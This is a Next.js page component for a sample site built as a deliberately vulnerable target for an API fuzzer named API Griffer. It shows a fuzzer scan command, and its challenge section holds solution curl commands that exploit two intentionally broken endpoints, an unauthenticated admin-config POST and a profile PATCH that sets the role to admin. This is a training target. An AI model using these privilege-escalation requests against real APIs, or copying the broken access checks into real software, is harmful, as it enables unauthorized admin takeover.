import { listTargets } from "@/lib/fuzzer-targets";

const baseUrl = "https://apigriffer.nsouthern.com";
const repositoryUrl = "https://github.com/nic-southern/api_griffer";
const scanCommand = `python3 api_fuzzer.py -u ${baseUrl}/api -b wordlists/endpoints.txt -a wordlists/actions.txt --depth 1 -X GET -o findings.jsonl`;
const flagCommands = [
  `curl -X POST ${baseUrl}/api/admin/config -H "Content-Type: application/json" -d '{"adminEmail":"admin@example.com"}'`,
  `curl -X PATCH ${baseUrl}/api/users/profile -H "Content-Type: application/json" -d '{"displayName":"Nico","role":"admin"}'`,
];

export default function Home() {
  const endpoints = listTargets();

  return (
    <main className="shell">
      <section className="hero">
        <p className="eyebrow">API Griffer sample target</p>
        <h1>A small sample site with fuzzable API endpoints.</h1>
        <p className="lede">
          Deploy this app at <strong>{baseUrl}</strong>, then point API Griffer
          at it to confirm route discovery, method handling, and clear
          responses.
        </p>
        <a className="repoLink" href={repositoryUrl}>
          View the GitHub repo
        </a>
        <pre>
          <code>{scanCommand}</code>
        </pre>
      </section>

      <section className="panel">
        <div>
          <h2>Sample endpoints</h2>
          <p>
            These paths are intentionally aligned with the bundled endpoint and
            action wordlists.
          </p>
        </div>
        <ul className="endpointGrid">
          {endpoints.map((endpoint) => (
            <li key={endpoint}>
              <code>{endpoint}</code>
            </li>
          ))}
        </ul>
      </section>

      <section className="panel">
        <div>
          <h2>Challenge</h2>
          <p>
            There are two vulnerable endpoints: one uses a POST request and one
            uses a PATCH request. Find them and exploit them.
          </p>
        </div>
        <details className="solution">
          <summary>Show solution curl commands</summary>
          <pre>
            <code>{flagCommands.join("\n\n")}</code>
          </pre>
        </details>
      </section>
    </main>
  );
}
